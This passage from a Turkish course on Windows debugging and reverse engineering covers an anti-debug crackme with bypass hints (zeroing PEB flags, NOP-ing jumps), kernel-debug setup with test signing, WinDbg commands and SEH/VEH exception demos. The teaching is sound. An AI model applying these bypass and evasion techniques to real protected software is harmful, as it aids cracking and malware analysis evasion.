        std::cout << "TESPIT EDILDI ✗" << std::endl;
        detected = true;
    } else {
        std::cout << "Gecildi ✓" << std::endl;
    }
    
    if (!detected) {
        SecretFunction();
    } else {
        std::cout << "\n  [-] Debugger tespit edildi! Bypass yap ve tekrar dene." << std::endl;
        std::cout << "\n  Ipuclari:" << std::endl;
        std::cout << "    #1: PEB+0x002 byte'ini 0 yap" << std::endl;
        std::cout << "    #2: PEB+0x0BC dword'unu 0 yap" << std::endl;
        std::cout << "    #3: CheckRemoteDebuggerPresent return'unda EAX=0 yap" << std::endl;
        std::cout << "    #4: JMP talimatini NOP'la veya condition'i flip et" << std::endl;
    }
    
    return 0;
}
```

---

## 6.6 — Visual Studio Debugger İleri Teknikler

### 🔬 Teknik Derinlik

```cpp
// vs_debug_demo.cpp
// Derleme: cl /EHsc /W4 /Zi /Od /std:c++17 vs_debug_demo.cpp
//   (/Zi = full debug info, /Od = no optimization)

#include <iostream>
#include <vector>
#include <string>
#include <cstdint>

struct NetworkPacket {
    uint32_t srcIP;
    uint32_t dstIP;
    uint16_t srcPort;
    uint16_t dstPort;
    uint8_t  protocol;
    uint8_t  flags;
    std::vector<uint8_t> payload;
};

class PacketAnalyzer {
    std::vector<NetworkPacket> packets_;
    int anomalyCount_ = 0;
    
public:
    void AddPacket(NetworkPacket pkt) {
        packets_.push_back(std::move(pkt));
    }
    
    // Bu fonksiyonda breakpoint koy ve aşağıdaki teknikleri uygula:
    void Analyze() {
        for (size_t i = 0; i < packets_.size(); i++) {
            auto& pkt = packets_[i];
            
            // ── DATA BREAKPOINT (VS): ──
            // &anomalyCount_ adresine "Data Breakpoint" koy
            // anomalyCount_ her değiştiğinde program duracak
            
            if (pkt.dstPort == 4444 || pkt.dstPort == 5555) {
                anomalyCount_++;
                std::cout << "  [!] Supheli port: " << pkt.dstPort << std::endl;
            }
            
            // ── CONDITIONAL BREAKPOINT (VS): ──
            // Bu satıra breakpoint koy, koşul: pkt.protocol == 6
            // Sadece TCP paketlerinde duracak
            
            if (pkt.payload.size() > 1000) {
                std::cout << "  [!] Buyuk payload: " << pkt.payload.size() 
                          << " byte" << std::endl;
            }
        }
        
        std::cout << "  Toplam anomali: " << anomalyCount_ << std::endl;
    }
};

int main() {
    std::cout << "=== VS Debugger Ileri Teknikler ===" << std::endl;
    
    PacketAnalyzer analyzer;
    
    // Test paketleri
    analyzer.AddPacket({0xC0A80001, 0xC0A80002, 12345, 80,   6, 0x02, {0x47, 0x45, 0x54}});
    analyzer.AddPacket({0xC0A80001, 0xC0A80003, 12346, 4444, 6, 0x02, std::vector<uint8_t>(50)});
    analyzer.AddPacket({0x0A000001, 0xC0A80001, 54321, 443, 17, 0x00, std::vector<uint8_t>(1200)});
    analyzer.AddPacket({0xC0A80005, 0xC0A80001, 9999, 5555,  6, 0x18, std::vector<uint8_t>(100)});
    
    /*
    ═══ VS DEBUGGER PRATIK REHBERİ ═══
    
    1. BREAKPOINT TÜRLERİ:
       F9           → Normal breakpoint
       Sağ tık → Conditions → pkt.dstPort == 4444
       Sağ tık → Actions → "{pkt.dstPort}" yazdır (durmadan log)
       Sağ tık → Hit Count → 3'üncü vuruşta dur
    
    2. WATCH PENCERESİ (Ctrl+Alt+W,1):
       packets_._Mypair._Myval2._Myfirst     → vector iç yapısı
       packets_.size()                         → eleman sayısı
       (char*)&pkt.payload[0],50              → payload'ı ASCII göster
       pkt.srcIP,x                             → hex formatında göster
       pkt,!                                   → doğal görüntüleme
    
    3. MEMORY PENCERESİ (Debug → Windows → Memory):
       &packets_[0]   → ilk paketin bellek düzeni
       @RSP            → stack'in tepesi
       @RCX            → 1. parametre (fonksiyon girişinde)
    
    4. NATVIS (Custom Visualizer):
       NetworkPacket için özel görselleştirme tanımla
       .natvis dosyasında IP adresleri "192.168.0.1" olarak gösterilir
    
    5. IMMEDIATE WINDOW (Ctrl+Alt+I):
       ? anomalyCount_    → değişken değerini göster
       anomalyCount_ = 0  → değeri değiştir (çalışma sırasında!)
    
    6. PARALLEL STACKS (Debug → Windows → Parallel Stacks):
       Multi-thread programda tüm thread'lerin call stack'ini
       grafik olarak gösterir
    
    7. DIAGNOSTIC TOOLS (Debug → Windows → Diagnostic Tools):
       CPU kullanımı, bellek tüketimi, event timeline
       IntelliTrace ile geçmiş breakpoint'lere geri dön
    */
    
    analyzer.Analyze();
    
    return 0;
}
```

---

## 6.7 — Kernel Debugging Kurulumu

### 🔬 Teknik Derinlik

Kernel debugging, Bölüm 15 (Kernel Driver) için zorunlu altyapıdır.

```
═══ KERNEL DEBUG KURULUMU (İki Makine / VM) ═══

1. HEDEF MAKİNE (debuggee — VM önerilir):
   
   ; Yönetici olarak CMD aç:
   bcdedit /debug on
   bcdedit /dbgsettings net hostip:<HOST_IP> port:50000
   ; Bir anahtar verilecek: Key=1.2.3.4 (kaydet!)
   
   ; Test signing (unsigned driver yüklemek için):
   bcdedit /set testsigning on
   
   ; Makineyi yeniden başlat

2. HOST MAKİNE (debugger — WinDbg çalışacak):
   
   WinDbg → File → Attach to Kernel
   → Net tab:
      Port: 50000
      Key: <hedef makinenin verdiği anahtar>
   → OK
   
   ; VM yeniden başlatınca bağlantı kurulacak

3. İLK KOMUTLAR:
   
   !process 0 0                    ; Tüm process'leri listele
   !process 0 0 notepad.exe        ; Belirli process'i bul
   .process /i /p <EPROCESS_ADDR>  ; Process context'ine geç
   dt nt!_EPROCESS <addr>          ; EPROCESS yapısını göster
   !drvobj \Driver\Tcpip 2         ; Driver nesnesini göster
   lm                              ; Yüklü kernel modüllerini listele
```

```
═══ YAYGIN KERNEL DEBUG KOMUTLARI ═══

; Process/Thread
!process 0 0                       ; Tüm process'ler (kısa)
!process 0 7                       ; Tüm process'ler (detaylı)
!thread <addr>                     ; Thread detayı

; Bellek
!pool <addr>                       ; Pool allocation bilgisi  
!poolused                          ; Pool kullanım özeti
!address <addr>                    ; Adres bölge bilgisi
!vad <addr>                        ; VAD (Virtual Address Descriptor) ağacı

; Driver
!drvobj <name> 7                   ; Driver nesnesi detayı
!devobj <addr>                     ; Device nesnesi
!irpfind                           ; Bekleyen IRP'ler
!object \                          ; Object Manager namespace kökü

; Interrupt/Exception
!idt                               ; Interrupt Descriptor Table
!isr                               ; Interrupt Service Routines  
!exr -1                            ; Son exception kaydı
```

---

## 6.8 — Bölüm Özet Tablosu

| Araç | Ne Zaman Kullan | Temel Komut |
|------|-----------------|-------------|
| **Visual Studio** | Geliştirme sırasında, kendi kodun | F5, F9, F10, F11, Watch |
| **WinDbg** | Crash dump, kernel debug, sistem analizi | `!analyze -v`, `dt`, `k`, `dd` |
| **x64dbg** | Reverse engineering, anti-debug bypass | F2, F7, F8, F9, Memory Map |
| **DbgHelp API** | Program içinden sembol çözümleme | `SymFromAddr`, `StackWalk64` |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Crash Analyzer" (Temel)
`crasher.cpp`'yi derle, 4 farklı crash türünü çalıştır, her birinin `.dmp` dosyasını WinDbg ile aç ve `!analyze -v` çıktısını yorumla. Her crash için:
- Exception kodu nedir?
- Hangi fonksiyonda oldu?
- Register'lar o anda ne durumda?

### Ödev 2: "Anti-Debug Bypass Challenge" (Orta)
`anti_debug_target.cpp`'yi derle ve x64dbg ile tüm koruma kontrollerini bypass ederek gizli mesaja ulaş. Her bypass adımını ekran görüntüsü ile belgele.

### Ödev 3: "Process Inspector Script" (İleri)
WinDbg JavaScript scripting (`dx` komutu) kullanarak: Mevcut tüm process'leri listele, her birinin PEB'indeki `ImageBaseAddress`, `BeingDebugged`, ve yüklü modül sayısını çıkart. Sonucu tablo formatında göster.

```javascript
// WinDbg JavaScript örneği (dx komutu):
// dx @$cursession.Processes.Select(p => new { 
//     Name: p.Name, 
//     PID: p.Id,
//     Threads: p.Threads.Count()
// })
```

---

*Sonraki Bölüm: **Bölüm 7 — Exception Handling: SEH, VEH, C++ Exceptions ve Stack Unwinding***


# BÖLÜM 7: Exception Handling — SEH, VEH, C++ Exceptions ve Stack Unwinding

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bir program iki şekilde hata yapar: ya crash olur, ya da sessizce yanlış sonuç üretir. Exception handling, crash'i kontrollü bir çöküşe dönüştürür — ama aynı zamanda saldırganların ve savunucuların elinde güçlü bir silaha."*

---

## 7.0 — Bu Bölümde Ne Öğreneceksin?

- **SEH** (Structured Exception Handling) — Windows'un native hata mekanizması
- **VEH** (Vectored Exception Handling) — global exception yakalamayı
- **C++ exception** mekanizmasının SEH üzerine nasıl inşa edildiğini
- **Stack unwinding** sürecini — exception fırlatıldığında neler olduğunu
- **Anti-debug** ve **evasion** tekniklerinde exception'ların kullanımını
- Exception'lar ile kontrol akışı manipülasyonu (exception-based control flow)
- Her konuda çalışan projeler ve gerçek dünya senaryoları

---

## 7.1 — Windows Exception Mimarisi

### 🏘️ Köylü Mantığı

Bir fabrikada kaza oluyor. Üç seviyede müdahale sistemi var:

1. **Güvenlik kamerası (VEH):** Fabrikanın HER yerini izler. Kaza nerede olursa olsun, İLK ÖNCE kamera görür. 
2. **Bölüm amiri (SEH):** Her bölümün kendi amiri var. Kaza kendi bölümünde mi diye bakar, çözebiliyorsa çözer.
3. **Fabrika müdürü (Unhandled Exception Filter):** Hiçbir amir çözemediyse, müdür devreye girer — genellikle fabrikayı kapatır (crash).

### 🔬 Teknik Derinlik

#### 7.1.1 — Exception Akış Sırası

```
Donanım/OS bir exception üretir (ACCESS_VIOLATION, DIVIDE_BY_ZERO, vb.)
│
├─ 1. Kernel mode: KiDispatchException
│     └→ Exception'ı user-mode'a gönder
│
├─ 2. First-chance: VEH handler'lar (AddVectoredExceptionHandler)
│     └→ İLK kayıtlanan → SON kayıtlanan sırasıyla
│     └→ EXCEPTION_CONTINUE_EXECUTION → düzelt ve devam et
│     └→ EXCEPTION_CONTINUE_SEARCH → sonraki handler'a geç
│
├─ 3. First-chance: SEH handler zinciri (__try/__except)
│     └→ En içteki → en dıştaki sırasıyla (stack unwind sırası)
│     └→ Filter expression:
│           EXCEPTION_EXECUTE_HANDLER → yakala
│           EXCEPTION_CONTINUE_SEARCH → sonrakine geç
│           EXCEPTION_CONTINUE_EXECUTION → düzelt ve devam et
│
├─ 4. C++ catch blokları (SEH üzerine inşa edilmiş)
│     └→ Tip eşleştirmesi: catch(std::exception&), catch(...)
│
├─ 5. Unhandled Exception Filter (SetUnhandledExceptionFilter)
│     └→ Son şans — crash dump üret, hata raporla
│
├─ 6. VEH "last chance" handler'lar (son parametre = 1 ile kaydedilenler)
│
└─ 7. Kernel: Process terminate (STATUS_UNHANDLED_EXCEPTION)
      └→ BSOD (kernel mode exception ise)
```

#### 7.1.2 — Exception Kodları (Sık Karşılaşılanlar)

```
Kod                          Hex            Açıklama
─────────────────────────    ──────────    ─────────────────────────────────
STATUS_ACCESS_VIOLATION      0xC0000005    Geçersiz bellek erişimi (en yaygın)
STATUS_STACK_OVERFLOW        0xC00000FD    Stack taşması
STATUS_INTEGER_DIVIDE_BY_ZERO 0xC0000094   Sıfıra bölme
STATUS_BREAKPOINT            0x80000003    INT3 (debugger breakpoint)
STATUS_SINGLE_STEP           0x80000004    Trap flag (single stepping)
STATUS_ILLEGAL_INSTRUCTION   0xC000001D    Geçersiz CPU talimatı (UD2)
STATUS_IN_PAGE_ERROR         0xC0000006    Sayfa okunamadı (disk hatası)
STATUS_GUARD_PAGE_VIOLATION  0x80000001    Guard page'e erişim
STATUS_HEAP_CORRUPTION       0xC0000374    Heap bozulması
EXCEPTION_CPP_THROW          0xE06D7363    C++ throw ("msc" ASCII)
```

> **Not:** `0xE06D7363` = `'m'<<24 | 's'<<16 | 'c'<<8 | 0x63` = "msc" (Microsoft C++). C++ `throw` ifadesi, işletim sistemi seviyesinde bu exception kodunu kullanır.

---

## 7.2 — SEH (Structured Exception Handling)

### 🔬 Teknik Derinlik

SEH, Windows'un **C-seviyesinde** exception handling mekanizmasıdır. C++ exception'ları SEH'in üzerine inşa edilmiştir.

#### 7.2.1 — `__try` / `__except` / `__finally`

```cpp
// seh_basics.cpp
// Derleme: cl /EHa /W4 /std:c++17 seh_basics.cpp
//   /EHa = Asynchronous exception handling (SEH + C++ birlikte)

#include <Windows.h>
#include <iostream>
#include <cstdint>

// ── Temel SEH kullanımı ──
void BasicSEH() {
    std::cout << "\n-- Temel SEH --" << std::endl;
    
    __try {
        std::cout << "  [1] __try blogu basladi" << std::endl;
        
        // Kasıtlı ACCESS_VIOLATION
        int* ptr = nullptr;
        *ptr = 42;  // BOOM! → 0xC0000005
        
        std::cout << "  [2] Bu satir HICBIR ZAMAN calismaz" << std::endl;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        // Exception yakalandı
        DWORD code = GetExceptionCode();
        std::cout << "  [3] Exception yakalandi! Kod: 0x" << std::hex << code 
                  << std::dec << std::endl;
    }
    
    std::cout << "  [4] Program devam ediyor (crash olmadi!)" << std::endl;
}

// ── Filter Expression ile detaylı kontrol ──
DWORD FilterException(DWORD code, EXCEPTION_POINTERS* ep) {
    std::cout << "  [Filter] Exception kodu: 0x" << std::hex << code << std::dec << std::endl;
    
    if (code == EXCEPTION_ACCESS_VIOLATION) {
        // EXCEPTION_RECORD'dan erişim bilgisini al
        auto* record = ep->ExceptionRecord;
        ULONG_PTR accessType = record->ExceptionInformation[0]; // 0=read, 1=write, 8=DEP
        ULONG_PTR address    = record->ExceptionInformation[1]; // Hedef adres
        
        std::cout << "  [Filter] " 
                  << (accessType == 0 ? "READ" : accessType == 1 ? "WRITE" : "EXECUTE")
                  << " erisimi adres: 0x" << std::hex << address << std::dec << std::endl;
        
        return EXCEPTION_EXECUTE_HANDLER;  // Yakala
    }
    
    if (code == EXCEPTION_INT_DIVIDE_BY_ZERO) {
        return EXCEPTION_EXECUTE_HANDLER;  // Yakala
    }
    
    // Bilinmeyen exception → sonraki handler'a aktar
    return EXCEPTION_CONTINUE_SEARCH;
}

void FilteredSEH() {
    std::cout << "\n-- Filtered SEH --" << std::endl;
    
    __try {
        // Test 1: nullptr yazma
        int* p = nullptr;
        *p = 42;
    }
    __except (FilterException(GetExceptionCode(), GetExceptionInformation())) {
        std::cout << "  → Exception islendi" << std::endl;
    }
    
    __try {
        // Test 2: sıfıra bölme
        volatile int a = 10, b = 0;
        volatile int c = a / b;
        (void)c;
    }
    __except (FilterException(GetExceptionCode(), GetExceptionInformation())) {
        std::cout << "  → Exception islendi" << std::endl;
    }
}

// ── __finally bloğu ──
void FinallyDemo() {
    std::cout << "\n-- __finally Demo --" << std::endl;
    
    HANDLE hFile = INVALID_HANDLE_VALUE;
    
    __try {
        hFile = CreateFileA("test_seh.tmp", GENERIC_WRITE, 0, nullptr,
                            CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        
        if (hFile == INVALID_HANDLE_VALUE) {
            std::cout << "  Dosya acilamadi" << std::endl;
            return;  // __finally YINE DE çalışır!
        }
        
        std::cout << "  Dosya acildi, handle: 0x" << std::hex 
                  << reinterpret_cast<uintptr_t>(hFile) << std::dec << std::endl;
        
        // İş yap...
        const char* data = "Hello SEH!";
        DWORD written;
        WriteFile(hFile, data, 10, &written, nullptr);
        
        // Kasıtlı hata (isteğe bağlı — yine de handle kapanacak)
        // int* crash = nullptr; *crash = 1;
    }
    __finally {
        // Bu blok HER ZAMAN çalışır:
        //   - Normal çıkış
        //   - Exception oluşması
        //   - return ile erken çıkış
        //   - __leave ile çıkış
        
        if (hFile != INVALID_HANDLE_VALUE) {
            CloseHandle(hFile);
            std::cout << "  __finally: Handle kapatildi ✓" << std::endl;
        }
        
        // Abnormal termination mi?
        if (AbnormalTermination()) {
            std::cout << "  __finally: ANORMAL cikis (exception veya jump)" << std::endl;
        } else {
            std::cout << "  __finally: Normal cikis" << std::endl;
        }
    }
    
    DeleteFileA("test_seh.tmp");
}

int main() {
    std::cout << "=== SEH (Structured Exception Handling) ===" << std::endl;
    
    BasicSEH();
    FilteredSEH();
    FinallyDemo();
    
    return 0;
}
```

#### 7.2.2 — SEH İç Yapısı (x64)

x64 Windows'ta SEH, **table-based** (tablo tabanlı) çalışır — x86'daki stack-based zincirden farklıdır:

```
x86 SEH (eski — stack-based):
  FS:[0x00] → EXCEPTION_REGISTRATION_RECORD zinciri (stack'te)
  Her __try bloğu stack'e yeni bir kayıt ekler
  ⚠️ SEH overwrite attack mümkün (stack buffer overflow ile)

x64 SEH (modern — table-based):
  PE dosyasının .pdata section'ında RUNTIME_FUNCTION tablosu
  Her fonksiyon için unwind bilgisi PE'de sabit
  Stack'te SEH kaydı YOK → overwrite attack İMKANSIZ
  
  .pdata yapısı:
  ┌──────────────────────────────┐
  │ BeginAddress (RVA)           │  ← Fonksiyon başlangıcı
  │ EndAddress (RVA)             │  ← Fonksiyon sonu
  │ UnwindInfoAddress (RVA)      │  ← Unwind bilgisi pointer
  └──────────────────────────────┘
  
  UNWIND_INFO:
  ┌──────────────────────────────┐
  │ Version, Flags, Prolog size  │
  │ Frame register, offset       │
  │ UNWIND_CODE dizisi           │  ← Prologue'u geri sarmak için talimatlar
  │ Exception handler RVA        │  ← __except handler adresi
  │ Language-specific data       │  ← C++/SEH ek bilgi
  └──────────────────────────────┘
```

---

## 7.3 — VEH (Vectored Exception Handling)

### 🏘️ Köylü Mantığı

SEH fonksiyon-bazlıydı — her fonksiyonun kendi `__try` bloğu var. VEH ise **global**dır — process'teki HER exception'ı, nerede olursa olsun yakalayabilir. Güvenlik kamerası gibi tüm fabrikayı izler.

### 🔬 Teknik Derinlik

```cpp
// veh_demo.cpp
// Derleme: cl /EHa /W4 /std:c++17 veh_demo.cpp

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstdint>
#include <mutex>

// ═══════════════════════════════════════
// Global VEH Handler
// ═══════════════════════════════════════

// Exception sayacı
static int g_exceptionCount = 0;
static std::mutex g_mutex;

LONG WINAPI GlobalExceptionHandler(EXCEPTION_POINTERS* ep) {
    std::lock_guard<std::mutex> lock(g_mutex);
    g_exceptionCount++;
    
    auto* record  = ep->ExceptionRecord;
    auto* context = ep->ContextRecord;
    
    DWORD code = record->ExceptionCode;
    
    // Bazı exception'ları sessizce geç (output buffer exceptions vb.)
    if (code == 0x406D1388) {  // SetThreadName exception (VS debug)
        return EXCEPTION_CONTINUE_SEARCH;
    }
    
    std::cout << "\n  ┌─── VEH Handler [#" << g_exceptionCount << "] ───" << std::endl;
    std::cout << "  │ Kod     : 0x" << std::hex << std::setfill('0') 
              << std::setw(8) << code << std::dec << std::setfill(' ') << std::endl;
    std::cout << "  │ Adres   : 0x" << std::hex << std::setfill('0') 
              << std::setw(16) << reinterpret_cast<uintptr_t>(record->ExceptionAddress) 
              << std::dec << std::setfill(' ') << std::endl;
    std::cout << "  │ RIP     : 0x" << std::hex << context->Rip << std::dec << std::endl;
    
    // ACCESS_VIOLATION detayları
    if (code == EXCEPTION_ACCESS_VIOLATION && record->NumberParameters >= 2) {
        const char* type = "UNKNOWN";
        switch (record->ExceptionInformation[0]) {
            case 0: type = "READ"; break;
            case 1: type = "WRITE"; break;
            case 8: type = "DEP/EXECUTE"; break;
        }
        std::cout << "  │ Erisim  : " << type << " @ 0x" << std::hex 
                  << record->ExceptionInformation[1] << std::dec << std::endl;
    }
    
    // BREAKPOINT (INT3) — anti-debug tekniklerinde kullanılır
    if (code == EXCEPTION_BREAKPOINT) {
        std::cout << "  │ INT3 yakalandi — RIP'i ileri al" << std::endl;
        context->Rip++;  // INT3'ün 1 byte'ını atla
        std::cout << "  └─── CONTINUE_EXECUTION ───" << std::endl;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    
    // SINGLE_STEP (Trap Flag)
    if (code == EXCEPTION_SINGLE_STEP) {
        std::cout << "  │ Single-step trap yakalandi" << std::endl;
        std::cout << "  └─── CONTINUE_EXECUTION ───" << std::endl;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    
    std::cout << "  └─── CONTINUE_SEARCH ───" << std::endl;
    return EXCEPTION_CONTINUE_SEARCH;  // Diğer handler'lara aktar
}

// ═══════════════════════════════════════
// Exception Düzeltme (Self-Healing Code)
// ═══════════════════════════════════════

// Nullptr erişimini yakala ve düzelt
static int g_fixupValue = 99;

LONG WINAPI FixupHandler(EXCEPTION_POINTERS* ep) {
    if (ep->ExceptionRecord->ExceptionCode == EXCEPTION_ACCESS_VIOLATION) {
        // NULL pointer erişimi → geçerli bir adrese yönlendir
        // Bu teknik, lazy allocation ve copy-on-write'da kullanılır
        
        // RCX (1. parametre, this veya pointer) NULL mı kontrol et
        // Basit düzeltme: access violation olduğunda bir yedek değer kullan
        std::cout << "  [Fixup] NULL pointer düzeltiliyor..." << std::endl;
        
        // Tehlikeli ama eğitici: RIP'i "kurtarma" fonksiyonuna yönlendiremeyiz
        // Bunun yerine SEH ile birlikte kullanılır
        return EXCEPTION_CONTINUE_SEARCH;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

// ═══════════════════════════════════════
// Guard Page Exception (Lazy Commit)
// ═══════════════════════════════════════

void GuardPageDemo() {
    std::cout << "\n-- Guard Page Demo --" << std::endl;
    
    // 64 KB bellek ayır (reserve + commit)
    void* mem = VirtualAlloc(nullptr, 65536, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!mem) return;
    
    // İlk sayfayı guard page yap
    DWORD oldProt;
    VirtualProtect(mem, 4096, PAGE_READWRITE | PAGE_GUARD, &oldProt);
    
    std::cout << "  Guard page ayarlandi: 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(mem) << std::dec << std::endl;
    
    // Guard page'e erişim → STATUS_GUARD_PAGE_VIOLATION (0x80000001)
    // Exception handler bunu yakalar, guard flag otomatik temizlenir
    __try {
        *static_cast<int*>(mem) = 42;
        std::cout << "  [!] Guard exception bekleniyor..." << std::endl;
    }
    __except (GetExceptionCode() == STATUS_GUARD_PAGE_VIOLATION 
              ? EXCEPTION_EXECUTE_HANDLER : EXCEPTION_CONTINUE_SEARCH) {
        std::cout << "  [+] Guard page exception yakalandi! (ilk erisim tespit edildi)" 
                  << std::endl;
    }
    
    // İkinci erişim — guard flag zaten temizlendi, normal erişim
    *static_cast<int*>(mem) = 42;
    std::cout << "  [+] İkinci erisim basarili (guard temizlendi)" << std::endl;
    
    VirtualFree(mem, 0, MEM_RELEASE);
    
    std::cout << "  [i] Stack growth da bu mekanizmayi kullanir!" << std::endl;
    std::cout << "  [i] Stack'in her sayfasi guard page olarak baslar" << std::endl;
    std::cout << "  [i] Erisildikce commit edilir (lazy commit)" << std::endl;
}

int main() {
    std::cout << "=== VEH (Vectored Exception Handling) ===" << std::endl;
    
    // VEH handler kaydet (First = 1 → en önce çağrılır)
    PVOID vehHandle = AddVectoredExceptionHandler(1, GlobalExceptionHandler);
    std::cout << "  [+] VEH handler kaydedildi" << std::endl;
    
    // ── Test 1: INT3 (breakpoint) exception ──
    std::cout << "\n-- INT3 Breakpoint Test --" << std::endl;
    __try {
        __debugbreak();  // INT3 fırlat → VEH yakalayıp RIP++ yapacak
        std::cout << "  INT3'ten sonra devam edildi ✓" << std::endl;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        std::cout << "  SEH yakaladi (VEH handle etmediyse)" << std::endl;
    }
    
    // ── Test 2: ACCESS_VIOLATION ──
    std::cout << "\n-- Access Violation Test --" << std::endl;
    __try {
        volatile int* bad = reinterpret_cast<int*>(0xDEAD);
        *bad = 42;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        std::cout << "  Access violation SEH tarafindan islendi ✓" << std::endl;
    }
    
    // ── Test 3: Guard page ──
    GuardPageDemo();
    
    // Handler'ı kaldır
    RemoveVectoredExceptionHandler(vehHandle);
    std::cout << "\n  [+] VEH handler kaldirildi" << std::endl;
    std::cout << "  Toplam exception: " << g_exceptionCount << std::endl;
    
    return 0;
}
```

---

## 7.4 — C++ Exception Mekanizması

### 🔬 Teknik Derinlik

C++ exception'ları (`throw`/`catch`) Windows'ta SEH üzerine inşa edilmiştir.

#### 7.4.1 — throw/catch İç Yapısı

```cpp
// C++ kodu:
throw std::runtime_error("hata");

// İşletim sistemi seviyesinde ne olur:
// 1. Exception nesnesi (std::runtime_error) heap'te oluşturulur
// 2. RaiseException() çağrılır:
//      ExceptionCode = 0xE06D7363 ("msc")
//      ExceptionInformation[0] = magic number
//      ExceptionInformation[1] = exception nesnesine pointer
//      ExceptionInformation[2] = ThrowInfo yapısına pointer (RTTI bilgisi)
// 3. SEH mekanizması devreye girer
// 4. Stack her frame'de unwind edilir — catch blokları aranır
// 5. Eşleşen catch bulunursa kontrol oraya aktarılır
// 6. Bulunamazsa → std::terminate() → abort()
```

#### 7.4.2 — Stack Unwinding

```
throw fırlatıldığında (Fonksiyon C → B → A zinciri):

    ┌─── Stack ────────────────────────────────┐
    │  Fonksiyon A  (catch bloğu var)          │
    │    → destructor'lar: obj1                │
    ├──────────────────────────────────────────┤
    │  Fonksiyon B  (catch bloğu yok)          │
    │    → destructor'lar: obj2, obj3          │  ← Unwind: obj3.~(), obj2.~()
    ├──────────────────────────────────────────┤
    │  Fonksiyon C  (throw burada)             │
    │    → destructor'lar: obj4, obj5          │  ← Unwind: obj5.~(), obj4.~()
    └──────────────────────────────────────────┘
    
Süreç:
  1. C'de throw fırlatılır
  2. C'deki yerel nesneler ters sırada destroy edilir (obj5, obj4)
  3. B'de catch aranır → yok → B'deki nesneler destroy edilir (obj3, obj2)
  4. A'da catch aranır → BULUNDU → kontrol catch bloğuna geçer
  5. obj1 destroy edilMEZ (A'nın scope'u devam ediyor)
```

### 📌 Mini Örnek: Stack Unwinding Gözlemcisi

```cpp
// unwind_observer.cpp
// Derleme: cl /EHsc /W4 /std:c++17 unwind_observer.cpp

#include <iostream>
#include <string>
#include <stdexcept>

// Destructor çağrısını izleyen sınıf
class Tracker {
    std::string name_;
    int level_;
    
public:
    Tracker(const std::string& name, int level) 
        : name_(name), level_(level) {
        std::string indent(level * 2, ' ');
        std::cout << indent << "[+] " << name_ << " olusturuldu" << std::endl;
    }
    
    ~Tracker() {
        std::string indent(level_ * 2, ' ');
        std::cout << indent << "[-] " << name_ << " DESTROY edildi (unwind)" << std::endl;
    }
    
    // Kopyalamayı engelle — sadece move
    Tracker(const Tracker&) = delete;
    Tracker& operator=(const Tracker&) = delete;
    Tracker(Tracker&& other) noexcept 
        : name_(std::move(other.name_)), level_(other.level_) {}
};

void FunctionC(bool doThrow) {
    std::cout << "      FunctionC girisi" << std::endl;
    Tracker c1("C::resource_1", 3);
    Tracker c2("C::resource_2", 3);
    
    if (doThrow) {
        std::cout << "      >>> THROW <<<" << std::endl;
        throw std::runtime_error("FunctionC'de hata olustu!");
        // c2 ve c1 burada destroy edilecek (ters sıra!)
    }
    
    std::cout << "      FunctionC normal cikis" << std::endl;
    // Normal çıkışta da c2, c1 sırasıyla destroy edilir
}

void FunctionB() {
    std::cout << "    FunctionB girisi" << std::endl;
    Tracker b1("B::database_conn", 2);
    Tracker b2("B::file_handle", 2);
    Tracker b3("B::network_socket", 2);
    
    FunctionC(true);  // Exception fırlatılacak
    
    // Bu satır ÇALIŞMAZ — exception fırlatıldı
    std::cout << "    BU SATIR HICBIR ZAMAN CALISTIRILMAZ" << std::endl;
}

void FunctionA() {
    std::cout << "  FunctionA girisi" << std::endl;
    Tracker a1("A::config", 1);
    
    try {
        Tracker a2("A::session", 1);
        FunctionB();
    }
    catch (const std::exception& e) {
        std::cout << "\n  ★ CATCH: \"" << e.what() << "\"" << std::endl;
        std::cout << "  ★ Tum ara nesneler temizlendi ✓\n" << std::endl;
    }
    
    std::cout << "  FunctionA devam ediyor (a1 hala yasyor)" << std::endl;
}

int main() {
    std::cout << "=== Stack Unwinding Gozlemcisi ===" << std::endl;
    std::cout << "\nCagri zinciri: main → A → B → C (throw!)\n" << std::endl;
    
    Tracker mainObj("main::app", 0);
    FunctionA();
    
    std::cout << "\nProgram normal sonlandi" << std::endl;
    
    // Beklenen çıktı sırası:
    // C::resource_2 destroy (ilk — en son oluşturulmuştu)
    // C::resource_1 destroy
    // B::network_socket destroy (B'ye dönüldü, catch yok → unwind)
    // B::file_handle destroy
    // B::database_conn destroy
    // A::session destroy (A'ya dönüldü, catch var → yakalandı)
    // CATCH mesajı
    // FunctionA devam ediyor
    // A::config destroy (FunctionA normal çıkış)
    // main::app destroy (main normal çıkış)
    
    return 0;
}
```

---

## 7.5 — `noexcept` ve Exception Safety

### 🔬 Teknik Derinlik

```cpp
// ═══ noexcept Spectifi ═══

// noexcept: "Bu fonksiyon asla exception fırlatmaz" garantisi
void SafeFunction() noexcept {
    // Exception fırlatırsa → std::terminate() → abort()
    // Derleyici bu bilgiyle daha agresif optimizasyon yapar
}

// noexcept operatörü (compile-time kontrol):
static_assert(noexcept(SafeFunction()), "Bu fonksiyon noexcept olmali!");

// Koşullu noexcept:
template<typename T>
void Process(T& obj) noexcept(noexcept(obj.DoWork())) {
    // T::DoWork() noexcept ise biz de noexcept'iz
    obj.DoWork();
}

// ═══ Exception Safety Seviyeleri ═══

// 1. No-throw guarantee (en güçlü):
//    Fonksiyon ASLA exception fırlatmaz.
//    → Destructor'lar, swap, move constructor
//    → noexcept ile işaretle

// 2. Strong exception safety (güçlü):
//    Exception olursa, nesne ÖNCEKİ durumuna döner.
//    → copy-and-swap idiom ile sağlanır

// 3. Basic exception safety (temel):
//    Exception olursa, nesne GEÇERLİ ama belirsiz bir durumda.
//    → Kaynak sızıntısı yok, invariant'lar korunuyor

// 4. No guarantee (yok):
//    Exception olursa her şey olabilir.
//    → KABUL EDİLEMEZ — minimum basic safety sağlanmalı

// ═══ Neden destructor'lar noexcept olmalı? ═══
// Stack unwinding sırasında destructor çağrılır.
